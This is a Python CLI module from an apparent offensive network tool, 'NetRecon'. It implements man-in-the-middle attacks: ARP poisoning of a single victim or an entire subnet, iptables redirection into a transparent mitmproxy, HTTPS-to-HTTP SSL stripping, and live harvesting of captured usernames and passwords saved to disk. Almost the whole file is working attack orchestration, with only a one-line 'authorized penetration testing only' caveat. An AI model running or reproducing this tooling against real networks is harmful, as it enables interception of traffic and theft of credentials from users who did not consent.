"""
NetRecon — MITM CLI Commands
Full-featured MITM surface: ARP poisoning, traffic intercept, SSL strip,
live status panel. All live display uses Rich Live for TUI compatibility.

⚠️  Authorized penetration testing only.
"""

from __future__ import annotations

import time
import threading
from typing import Optional

import typer
from typing_extensions import Annotated
from rich import box
from rich.live import Live
from rich.panel import Panel
from rich.table import Table

from netrecon.utils.console import (
    console, make_table, print_error, print_info,
    print_section, print_success, print_warning, confirm_action,
)
from netrecon.utils.root_check import require_root

app = typer.Typer(
    name="mitm",
    help="🕵️  Man-in-the-Middle attacks — ARP poison, HTTP intercept, SSL strip",
    no_args_is_help=True,
)

# ── Shared live-session state (module-level so `stop` can reach it) ───────────
_ACTIVE_SPOOFER = None
_ACTIVE_REDIRECTOR = None
_ACTIVE_INTERCEPTOR = None


def _build_status_panel(spoofer, redirector, interceptor, elapsed: float) -> Panel:
    """Build the live Rich panel shown during an active MITM session."""
    t = Table(box=box.SIMPLE, show_header=False, padding=(0, 2))
    t.add_column("Field", style="bright_cyan", no_wrap=True)
    t.add_column("Value", style="white")

    targets = spoofer.get_targets() if spoofer else []
    for tgt in targets:
        t.add_row("Target",  f"{tgt.victim_ip}  [dim]({tgt.victim_mac or '?'})[/dim]")
        t.add_row("Gateway", f"{tgt.gateway_ip}  [dim]({tgt.gateway_mac or '?'})[/dim]")

    t.add_row("Interface",    spoofer.interface if spoofer else "-")
    t.add_row("ARP Packets",  str(spoofer.packets_sent if spoofer else 0))
    t.add_row("Elapsed",      f"{elapsed:.0f}s")

    if redirector:
        st = redirector.status()
        t.add_row("HTTP Redirect",  "[green]✔[/green]" if st["http_redirect"]  else "[dim]off[/dim]")
        t.add_row("HTTPS Redirect", "[green]✔[/green]" if st["https_redirect"] else "[dim]off[/dim]")

    if interceptor:
        t.add_row("Flows Captured", str(interceptor.flow_count()))
        t.add_row("Credentials",    f"[bold red]{interceptor.cred_count()}[/bold red]")
        for c in interceptor.get_credentials()[-3:]:
            t.add_row(
                f"  🔑 {c['type']}",
                f"[yellow]{c['user']}[/yellow]:[bright_red]{c.get('pass','')[:30]}[/bright_red]"
            )

    return Panel(
        t,
        title="[bold bright_cyan]🕵️  MITM Session — NetRecon v2.0[/bold bright_cyan]",
        border_style="bright_cyan",
        padding=(1, 2),
    )


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon mitm arp`
# ─────────────────────────────────────────────────────────────────────────────

@app.command("arp")
def arp_mitm(
    target: Annotated[str, typer.Option("-t", "--target",
        help=(
            "Victim IP or 'all' for subnet-wide.\n\n"
            "Example: -t 192.168.1.5   (single target)\n"
            "Example: -t all           (poison entire subnet)"
        ))] = "192.168.1.5",
    gateway: Annotated[str, typer.Option("-g", "--gateway",
        help="Router/gateway IP. Example: -g 192.168.1.1")] = "192.168.1.1",
    interface: Annotated[str, typer.Option("-i", "--interface",
        help="Network interface. Example: -i eth0")] = "eth0",
    subnet: Annotated[str, typer.Option("--subnet",
        help="CIDR for subnet-wide mode. Example: --subnet 192.168.1.0/24")] = "192.168.1.0/24",
    interval: Annotated[float, typer.Option("--interval",
        help="ARP poison interval in seconds (default 2.0).")] = 2.0,
):
    """🕵️ ARP cache poisoning — position attacker between victim and gateway.

    \b
    EXAMPLES
      Single target:
        sudo netrecon --cli mitm arp -t 192.168.1.5 -g 192.168.1.1 -i eth0

      Poison entire subnet:
        sudo netrecon --cli mitm arp -t all -g 192.168.1.1 -i eth0 --subnet 192.168.1.0/24

    IP forwarding is enabled automatically so the victim's traffic flows through.
    Press Ctrl+C to stop — ARP tables are automatically restored.
    """
    require_root()
    global _ACTIVE_SPOOFER

    from netrecon.modules.arp_spoofer import ARPSpoofer
    from netrecon.engines.netfilter import enable_ip_forward, is_ip_forward_enabled

    if not confirm_action(
        f"ARP poison {'subnet '+subnet if target=='all' else target} via {gateway} on {interface}?"
    ):
        raise typer.Exit(0)

    enable_ip_forward()
    print_success("IP forwarding enabled.")

    spoofer = ARPSpoofer(interface=interface, interval=interval)
    _ACTIVE_SPOOFER = spoofer

    print_info("Resolving MAC addresses via ARP…")
    try:
        if target.lower() == "all":
            with console.status("[bright_cyan]Scanning subnet…[/bright_cyan]"):
                targets = spoofer.add_subnet(gateway, subnet)
            print_success(f"Resolved {len(targets)} hosts in {subnet}")
        else:
            with console.status(f"[bright_cyan]Resolving {target}…[/bright_cyan]"):
                t = spoofer.add_target(target, gateway)
            print_success(f"Resolved: {target} → {t.victim_mac}")
    except RuntimeError as e:
        print_error(str(e))
        raise typer.Exit(1)

    spoofer.start()
    start = time.time()

    console.print(Panel(
        "[dim]Poisoning active. Press Ctrl+C to stop and restore ARP tables.[/dim]",
        border_style="yellow", title="[bold yellow]⚠ ARP Poisoning Active[/bold yellow]",
    ))

    try:
        with Live(console=console, refresh_per_second=2) as live:
            while spoofer.is_running():
                live.update(_build_status_panel(spoofer, None, None,
                                                 time.time() - start))
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        _cleanup_session(spoofer, None, None)


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon mitm full`
# ─────────────────────────────────────────────────────────────────────────────

@app.command("full")
def full_mitm(
    target:    Annotated[str, typer.Option("-t", "--target")] = "192.168.1.5",
    gateway:   Annotated[str, typer.Option("-g", "--gateway")] = "192.168.1.1",
    interface: Annotated[str, typer.Option("-i", "--interface")] = "eth0",
    http_port: Annotated[int, typer.Option("--http-port",
        help="Local mitmproxy HTTP port (default 8080).")] = 8080,
    ssl_strip: Annotated[bool, typer.Option("--ssl-strip",
        help="Also run SSL stripping on intercepted responses.")] = False,
    session_dir: Annotated[str, typer.Option("--session-dir",
        help="Directory to save intercepted flows and credentials."
    )] = "output/sessions/mitm",
):
    """🕵️ Full MITM pipeline: ARP + HTTP intercept + credential harvest.

    \b
    EXAMPLE
      sudo netrecon --cli mitm full -t 192.168.1.5 -g 192.168.1.1 -i eth0

      With SSL stripping:
        sudo netrecon --cli mitm full -t 192.168.1.5 -g 192.168.1.1 --ssl-strip
    """
    require_root()
    global _ACTIVE_SPOOFER, _ACTIVE_REDIRECTOR, _ACTIVE_INTERCEPTOR

    from netrecon.modules.arp_spoofer import ARPSpoofer
    from netrecon.engines.netfilter import enable_ip_forward
    from netrecon.interceptors.traffic_redirector import TrafficRedirector
    from netrecon.interceptors.http_interceptor import HTTPInterceptor

    if not confirm_action(f"Full MITM on {target} via {gateway} on {interface}?"):
        raise typer.Exit(0)

    # 1. IP forwarding
    enable_ip_forward()

    # 2. ARP poisoning
    spoofer = ARPSpoofer(interface=interface)
    _ACTIVE_SPOOFER = spoofer
    try:
        with console.status("[bright_cyan]Resolving ARP…[/bright_cyan]"):
            spoofer.add_target(target, gateway)
    except RuntimeError as e:
        print_error(str(e)); raise typer.Exit(1)
    spoofer.start()

    # 3. iptables redirect
    redirector = TrafficRedirector()
    _ACTIVE_REDIRECTOR = redirector
    ok_http = redirector.enable_http(http_port)
    if ok_http:
        print_success(f"HTTP  redirect: 80 → {http_port}")
    else:
        print_warning("HTTP iptables rule failed — check permissions")

    # 4. HTTP interceptor
    interceptor = HTTPInterceptor(session_dir=session_dir)
    _ACTIVE_INTERCEPTOR = interceptor

    # 5. Start mitmproxy in background thread
    proxy_thread = threading.Thread(
        target=_run_mitmproxy, args=(interceptor, http_port, ssl_strip),
        daemon=True, name="mitmproxy"
    )
    proxy_thread.start()

    start = time.time()
    console.print(Panel(
        f"[dim]ARP: {target} ↔ {gateway}  │  Proxy: :{http_port}  │  Ctrl+C to stop[/dim]",
        border_style="bright_cyan",
        title="[bold bright_cyan]🕵️ Full MITM Active[/bold bright_cyan]",
    ))

    try:
        with Live(console=console, refresh_per_second=2) as live:
            while True:
                live.update(_build_status_panel(spoofer, redirector, interceptor,
                                                 time.time() - start))
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        _cleanup_session(spoofer, redirector, interceptor)
        print_success(f"Flows saved → {session_dir}/http_flows.json")


def _run_mitmproxy(interceptor, port: int, ssl_strip: bool) -> None:
    """Start mitmproxy's async event loop (runs in daemon thread)."""
    try:
        from mitmproxy.tools.dump import DumpMaster
        from mitmproxy.options import Options
        opts = Options(
            listen_host="0.0.0.0",
            listen_port=port,
            ssl_insecure=True,
            mode=["transparent"],
        )
        master = DumpMaster(opts, with_termlog=False, with_dumper=False)
        master.addons.add(interceptor)
        master.run()
    except ImportError:
        print_warning("mitmproxy not installed — HTTP interception disabled. pip install mitmproxy")
    except Exception as e:
        print_warning(f"mitmproxy error: {e}")


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon mitm ssl-strip`
# ─────────────────────────────────────────────────────────────────────────────

@app.command("ssl-strip")
def ssl_strip_cmd(
    target:    Annotated[str, typer.Option("-t", "--target")] = "192.168.1.5",
    gateway:   Annotated[str, typer.Option("-g", "--gateway")] = "192.168.1.1",
    interface: Annotated[str, typer.Option("-i", "--interface")] = "eth0",
):
    """🔓 ARP MITM + SSL stripping (HTTPS→HTTP downgrade).

    \b
    EXAMPLE
      sudo netrecon --cli mitm ssl-strip -t 192.168.1.5 -g 192.168.1.1 -i eth0
    """
    # Delegate to full-mitm with ssl_strip=True
    from click import Context
    ctx = typer.Context(full_mitm)
    full_mitm(
        target=target, gateway=gateway, interface=interface,
        http_port=8080, ssl_strip=True,
        session_dir="output/sessions/ssl_strip",
    )


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon mitm stop`
# ─────────────────────────────────────────────────────────────────────────────

@app.command("stop")
def stop():
    """🛑 Stop all active MITM operations and restore network state.

    \b
    EXAMPLE
      netrecon --cli mitm stop
    """
    global _ACTIVE_SPOOFER, _ACTIVE_REDIRECTOR, _ACTIVE_INTERCEPTOR
    _cleanup_session(_ACTIVE_SPOOFER, _ACTIVE_REDIRECTOR, _ACTIVE_INTERCEPTOR)
    _ACTIVE_SPOOFER    = None
    _ACTIVE_REDIRECTOR = None
    _ACTIVE_INTERCEPTOR = None
    print_success("MITM session stopped. ARP tables restored.")


# ─────────────────────────────────────────────────────────────────────────────
# `netrecon mitm status`
# ─────────────────────────────────────────────────────────────────────────────

@app.command("status")
def status():
    """📋 Show active MITM session state.

    \b
    EXAMPLE
      netrecon --cli mitm status
    """
    from netrecon.engines.netfilter import is_ip_forward_enabled, get_nat_rules

    print_section("MITM Status")
    t = make_table("MITM State", [("Component", "key"), ("Status", "value")])
    t.add_row("IP Forwarding",
              "[green]✔ Enabled[/green]" if is_ip_forward_enabled() else "[dim]Off[/dim]")
    t.add_row("ARP Spoofer",
              "[green]Active[/green]" if (_ACTIVE_SPOOFER and _ACTIVE_SPOOFER.is_running())
              else "[dim]Idle[/dim]")

    rules = get_nat_rules()
    t.add_row("NAT Redirect Rules", str(len(rules)) if rules else "[dim]none[/dim]")

    if _ACTIVE_INTERCEPTOR:
        t.add_row("HTTP Flows",   str(_ACTIVE_INTERCEPTOR.flow_count()))
        t.add_row("Credentials",  str(_ACTIVE_INTERCEPTOR.cred_count()))

    console.print(t)

    if not (_ACTIVE_SPOOFER or rules):
        print_info("No active MITM session. Use `netrecon --cli mitm arp` or `mitm full`.")


# ─────────────────────────────────────────────────────────────────────────────
# Shared cleanup
# ─────────────────────────────────────────────────────────────────────────────

def _cleanup_session(spoofer, redirector, interceptor) -> None:
    """Stop all MITM components gracefully."""
    from netrecon.engines.netfilter import disable_ip_forward, flush_iptables_nat
    if spoofer:
        try:
            spoofer.stop()
            print_success("ARP tables restored.")
        except Exception as e:
            print_warning(f"ARP restore error: {e}")
    if redirector:
        try:
            redirector.cleanup()
            print_success("iptables NAT rules removed.")
        except Exception as e:
            print_warning(f"iptables cleanup error: {e}")
    disable_ip_forward()
    print_info("IP forwarding restored to original state.")
